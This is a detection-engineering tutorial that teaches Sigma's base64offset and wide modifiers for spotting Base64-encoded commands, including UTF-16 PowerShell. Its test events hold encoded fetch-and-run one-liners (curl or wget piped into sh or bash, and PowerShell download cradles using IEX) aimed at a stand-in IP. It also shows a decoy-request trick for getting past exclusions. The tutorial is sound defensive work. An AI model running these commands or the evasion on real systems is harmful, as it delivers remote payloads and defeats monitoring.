---
icon: hunt
title: Base64 offset
description: Match Base64-encoded commands at any byte alignment, including PowerShell's UTF-16 encoded commands.
badges: ["base64offset", "wide", "filters"]
attack: ["T1027", "T1059.001"]
---

Base64-encoding a command is the cheapest obfuscation there is. The command still runs, but the URL or tool name you wrote your rule around never appears in the log, so a rule that looks for the literal string sees nothing. The usual next step is Sigma's `base64` modifier, and that only catches one of the three ways the string can line up inside the encoding. This page walks through why, and what to use instead.

> [!TIP] Do this
> 1. Search encoded text with `CommandLine|base64offset|contains`, and add `wide` for PowerShell: `CommandLine|wide|base64offset|contains`.
> 2. Exclude by parent process or path in a [filter file](/docs/pipelines/filters), never by text the attacker writes inside the encoded blob.

## Base64 bit groups

Base64 reads its input three bytes at a time, splits those 24 bits into four groups of six, and maps each group to one character of `A-Z`, `a-z`, `0-9`, `+` and `/`. For `htt`, the bytes `0x68 0x74 0x74` become the groups 26, 7, 17 and 52, which encode as `aHR0`. The trailing `p` starts a new group that gets padded with `=`, which is why `http` encodes to `aHR0cA==`. Hover a character in the explorer to trace its bits.

<Base64Explorer text="http" :offsets="false" />

Two things fall out of this that matter for detection. The encoded text shares no characters with the original, so `contains: 'http'` will never match it. And because each output character mixes bits from neighbouring bytes, the encoding of a word changes depending on the bytes in front of it, which is the part that trips up most rules.

## The naive rule

Start with the rule most people write first. It looks for URLs on Linux command lines, and each test event decodes a script and pipes it straight into a shell, the way a dropper or a copy-pasted install one-liner would.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Only the harmless event passes, and only because nothing in it looks like a URL. Before reading on, try to fix the rule in the editor by adding `|base64` between `CommandLine` and `|contains`, then watch the completion bar.

## Fixing it with `base64offset`

Your edit still matches nothing, because the `base64` modifier encodes the whole value once, padding included. `http://` becomes `aHR0cDovLw==`, and that string only appears when `http://` is the whole encoded value. In a real command the URL sits somewhere in the middle, and depending on how many bytes come before it, it falls at one of three positions in a three-byte group and encodes three different ways.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

Move `http://` along by one or two bytes in the explorer below to see it happen. The dashed characters at each edge mix in bits from the neighbouring bytes, so they change with context, while the solid middle stays fixed for a given offset. That stable middle is the fragment `base64offset` searches for.

<Base64Explorer text="http://" :offset="1" />

Change `|base64` to `|base64offset` in the editor and all four events pass. Here is the fixed rule.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker pipes a base64 curl download into sh, URL at offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "An attacker pipes a base64 wget download into bash, URL at offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "An attacker uses Python to fetch a base64 URL, encoded at offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Look at the converted query and you will see two values turned into six wildcard patterns. You could write those by hand, but a missing offset never raises an error, it misses a third of the attacks with no warning, so I would always let the modifier generate them. Keep plain `base64` for values that always open the encoded text, such as a fixed file header.

## PowerShell and UTF-16

PowerShell adds a twist. Its [`-EncodedCommand`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) switch expects Base64 of UTF-16LE text, so every ASCII letter is followed by a zero byte and the encoding looks nothing like the Linux examples above. The `wide` modifier handles that by converting the value to UTF-16LE before `base64offset` encodes it. As a bonus, matching the encoded content means you no longer care whether the attacker spelled the switch `-e`, `-ec` or `-enc`.

False positives come next. In this example a monitoring agent runs an encoded command against `http://127.0.0.1` every few minutes, and the obvious first attempt excludes it by that local URL.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="15-19"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The last event shows the problem. It requests `http://127.0.0.1/` first and then downloads a script from outside, and because `filter_local` matches anywhere in the command, it hides the real download too. Any attacker who guesses the exclusion can add a local request and walk straight past the rule. Before reading on, try to fix it in the editor. The health check always comes from one specific parent process, and the decoy does not.

## Excluding by parent

The parent process is a much better anchor, because it is not something the attacker gets to write into the command line. I would also move the exclusion out of the rule and into a filter file. The monitoring agent is a fact about this environment rather than about the technique, and it will trip your other PowerShell rules as well. A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) names the rules it applies to by `id`, and the converter adds its condition to each of them.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="2"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker launches hidden encoded PowerShell from cmd to download and run a script", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "An attacker runs encoded pwsh from cmd to download an exe over HTTPS", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "The Contoso monitor agent runs encoded PowerShell to check a localhost health endpoint", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "A user decodes a base64 uptime command that holds no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "An attacker hides a real download behind a decoy localhost request", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```
```yaml filter focus="6-12"
title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
```

All five events now pass. The filter becomes a `NOT (...)` clause on the converted query, and the decoy still alerts because it runs under `cmd.exe` rather than the monitoring agent. The next time the agent trips a different rule, you add one ID to `rules:` and you are done.

It is worth looking at the converted Splunk query for this rule and filter, which runs to 542 characters with nine encoded fragments. Nobody reviewing that could tell `http://127.0.0.1` from `http://127.0.0.2`, whereas in the filter file the same change is a one-line diff that anyone can read. That reviewability is the main reason I keep exclusions for encoded rules in Sigma rather than in the SIEM.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [SigmaHQ: Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
